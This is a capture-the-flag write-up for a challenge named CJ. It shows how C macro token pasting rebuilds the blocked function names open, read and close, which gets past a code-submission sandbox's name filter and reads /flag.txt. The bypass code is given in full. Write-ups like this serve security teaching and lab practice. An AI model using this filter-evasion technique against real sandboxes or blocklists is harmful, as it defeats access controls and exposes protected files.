# CJ

**Category:** Misc  
**Flag:** `INTECHFEST{AST-P4rs3r_C0nfus1on_is_a_R3al_Th1nG}`

## 1. Bypassing the parser restrictions

The service accepts Base64-encoded C code, but removes ordinary lines and rebuilds the submitted code inside `int run()`.

Direct calls to `open`, `read`, and `close` are blocked, including calls hidden inside `#define` lines. The sandbox also compiles and runs the resulting binary under seccomp.

## 2. Macro token fusion

C macro concatenation can reconstruct blocked function names without spelling them in the AST:

```c
#define callFunc(a, b, params) a##b params

int fd = callFunc(o, pen, ("/flag.txt", O_RDONLY));
char buffer[512];
callFunc(re, ad, (fd, buffer, sizeof(buffer)));
puts(buffer);
callFunc(cl, ose, (fd));
```

Macro expansion produces:

- `open("/flag.txt", O_RDONLY)`
- `read(fd, buffer, sizeof(buffer))`
- `close(fd)`

The submitted source avoids direct use of the blacklisted names, while the parser and generated binary see the expanded calls.

## 3. Payload

Base64-encode the C source and submit it to the service. The generated executable reads `/flag.txt` and prints the flag.
